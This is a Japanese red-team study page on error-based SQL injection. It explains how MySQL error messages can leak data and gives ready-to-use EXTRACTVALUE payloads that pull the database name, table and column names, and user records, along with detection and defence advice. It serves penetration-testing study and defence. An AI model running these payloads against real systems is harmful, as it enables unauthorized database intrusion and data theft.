---
tags: [RedTeam, WebSecurity, SQLInjection]
aliases: [Error-Based SQLi, Error-Based SQL Injection]
---
# Error-Based SQL Injection

## 1. 概要

Error-Based SQL Injectionは、データベースが返すエラーメッセージや例外挙動を利用して、SQL Injectionの成立を確認したり、データベース内部の情報を取得したりする手法。

SQL構文エラー、型変換エラー、関数の実行エラーなどが情報源となる。

特に、**SQLの実行結果が画面に表示されなくても、エラーメッセージに取得対象の値を埋め込むことで情報を取得できる**点が特徴である。

## 2. 攻撃原理

アプリケーションが入力値をSQL文へ不適切に連結し、入力値がSQL構文として解釈されると、データベースでエラーが発生する。

エラー内容がHTTPレスポンスなどに露出する場合、その内容を利用して内部情報を推測・取得できる。

### 2.1 構文エラーによるSQLiの確認

例えば、入力値が次のSQL文に連結されるとする。

```sql
SELECT id, username
FROM users
WHERE username = '入力値'
```

入力値にシングルクォートを指定すると、SQL構文が不整合となる可能性がある。

```sql
'
```

ただし、構文エラーが発生しただけではSQL Injectionの成立を断定できない。入力検証やアプリケーション側の例外処理によってもエラーが発生するためである。

### 2.2 エラーへの情報埋め込み

DBMS固有の関数や型変換を利用し、取得対象の値をエラーメッセージに含める。

例えば、MySQLの`EXTRACTVALUE()`を利用すると、XPath式の評価エラーに指定した文字列が含まれる場合がある。

この性質を利用して、データベース名やテーブル名などをエラーへ埋め込む。

## 3. 成立条件

- SQL Injectionが成立している
- 入力値がSQLの構文や式に影響する
- DBMSでエラーを発生させられる
- エラーメッセージ、またはエラーによる応答差を観測できる
- 取得対象の情報を参照する権限がある

情報取得を目的とする場合、エラーに埋め込んだ値がHTTPレスポンスなどから読み取れることが重要となる。

## 4. 検証手順

### 4.1 通常時の応答を記録する

入力値を変更せずにリクエストを送信し、通常時の応答を記録する。

確認する項目：

- HTTPステータスコード
- レスポンス本文
- レスポンス長
- SQLエラーの有無
- アプリケーションの例外処理

### 4.2 構文境界を確認する

シングルクォートを使用する入力位置の場合、以下のような文字列で応答の変化を確認する。

```sql
'
```

```sql
''
```

シングルクォートの扱いによって応答が変化する場合、入力がSQLの構文に影響している可能性がある。

### 4.3 DBMSの種類を推定する

エラー文言、関数名、型変換の挙動などを観測する。

単一のエラー文言だけでDBMSを断定せず、複数の観測結果を組み合わせる。

### 4.4 エラーに情報を埋め込む

対象DBMSに応じたエラー誘発関数や型変換を利用し、エラーメッセージに値を含める。

### 4.5 メタデータから対象データへ進む

情報探索の流れ：

```text
DBMSの特定
     |
     v
現在のデータベース名
     |
     v
テーブル名
     |
     v
カラム名
     |
     v
対象カラムの値
```

## 5. コマンド・検証データ

以下はMySQLを対象としたペイロード例。

前提として、入力位置は文字列リテラル内であり、元のSQLの条件式に対して注入できるものとする。

元のSQL：

```sql
SELECT id, username
FROM users
WHERE username = '入力値'
```

### 5.1 エラーの発生を確認する

```sql
' AND EXTRACTVALUE(1, CONCAT(0x7e, DATABASE())) -- -
```

`EXTRACTVALUE()`はXPath式を評価する関数である。

この例では、`DATABASE()`の値をXPath式に埋め込み、エラーメッセージに含まれるかを確認する。

`0x7e`は`~`を表す16進数表記であり、取得した値の先頭に識別用の文字を付加している。

### 5.2 データベース名を取得する

```sql
' AND EXTRACTVALUE(
    1,
    CONCAT(0x7e, DATABASE())
) -- -
```

エラーに現在のデータベース名が含まれる場合、その値を確認する。

### 5.3 テーブル名を取得する

```sql
' AND EXTRACTVALUE(
    1,
    CONCAT(
        0x7e,
        (
            SELECT table_name
            FROM information_schema.tables
            WHERE table_schema = DATABASE()
            LIMIT 0,1
        )
    )
) -- -
```

`information_schema.tables`から、現在のデータベースに存在するテーブル名を取得する。

`LIMIT 0,1`は、取得対象を1件に限定するために使用している。

### 5.4 カラム名を取得する

```sql
' AND EXTRACTVALUE(
    1,
    CONCAT(
        0x7e,
        (
            SELECT column_name
            FROM information_schema.columns
            WHERE table_schema = DATABASE()
            AND table_name = 'users'
            LIMIT 0,1
        )
    )
) -- -
```

`information_schema.columns`から、対象テーブルのカラム名を取得する。

### 5.5 対象カラムのデータを取得する

```sql
' AND EXTRACTVALUE(
    1,
    CONCAT(
        0x7e,
        (
            SELECT username
            FROM users
            LIMIT 0,1
        )
    )
) -- -
```

対象テーブルの値をエラーへ埋め込む概念例。

取得対象の値がNULLの場合や、複数行を返すサブクエリを指定した場合は、期待した結果にならないことがある。

### 5.6 エラーメッセージの長さ制限

エラーに埋め込める文字列には、DBMSや関数による長さ制限がある。

長い値を取得する場合は、`SUBSTRING()`などで取得範囲を分割して確認する。

## 6. DBMS・環境による違い

| DBMS | 代表的なエラーの利用方法 |
|---|---|
| MySQL | `EXTRACTVALUE()`、`UPDATEXML()`、型変換エラー |
| PostgreSQL | 型変換エラー、関数の実行エラー |
| Microsoft SQL Server | `CONVERT()`、`CAST()`による型変換エラー |
| Oracle | 型変換エラー、XML関数など |
| SQLite | 型変換や関数の実行エラー |

MySQLの`EXTRACTVALUE()`と`UPDATEXML()`は、MySQL 8.0系では非推奨となっている。利用可能かどうかはバージョンによって異なる。

エラーの内容や取得できる情報は、DBMSの種類・バージョン・設定・権限によって異なる。

## 7. 実行結果の読み方

| 観測結果 | 解釈 |
|---|---|
| SQL syntax error | 入力がSQL構文へ影響した可能性 |
| 型変換エラー | DBまで入力が到達し、型処理に影響した可能性 |
| XPath syntax errorに値が含まれる | エラーに埋め込んだ値を取得できた可能性 |
| 一般化されたエラー | アプリケーションが詳細を隠蔽している可能性 |
| 応答に変化なし | エスケープ、パラメータ化、入力拒否などの可能性 |

エラーが発生しただけではSQLi確定ではない。再現性、入力値との因果関係、サーバー側ログやクエリを合わせて評価する。

## 8. 検知と防御

- 外部応答には一般化したエラーメッセージを返す
- 詳細な例外情報はサーバー側ログに限定する
- Prepared Statements / parameterized queriesを使用する
- DBアカウントを最小権限にする
- 同一エンドポイントでの異常なエラー率や入力パターンを監視する
- 不要なDBMS固有関数の実行権限を制限する

## 9. 失敗時の確認

- リクエストのContent-Typeと文字コード
- アプリケーション側の入力検証・エスケープ
- DBまでリクエストが到達しているか
- WAFやミドルウェアによる遮断
- エラーがログにのみ記録され、HTTP応答では隠されていないか
- DBMSの種類とバージョン
- エラー誘発関数が利用可能か
- メタデータ参照権限の有無
- エラーに埋め込んだ値が長さ制限で切り詰められていないか

## 10. 関連ページ

- [[Union_Based_SQLi|Union-Based SQLi]]
- [[Boolean_Based_SQLi|Boolean-Based SQLi]]
- [[Time_Based_SQLi|Time-Based SQLi]]
- [[Out_of_Band_SQLi|Out-of-Band SQLi]]
- [[03_RedTeam/05_InitialAccess/2_WebAttacks/SQLi/index|SQL Injection]]

## 11. 参考資料

- https://portswigger.net/web-security/sql-injection
- https://owasp.org/www-community/attacks/SQL_Injection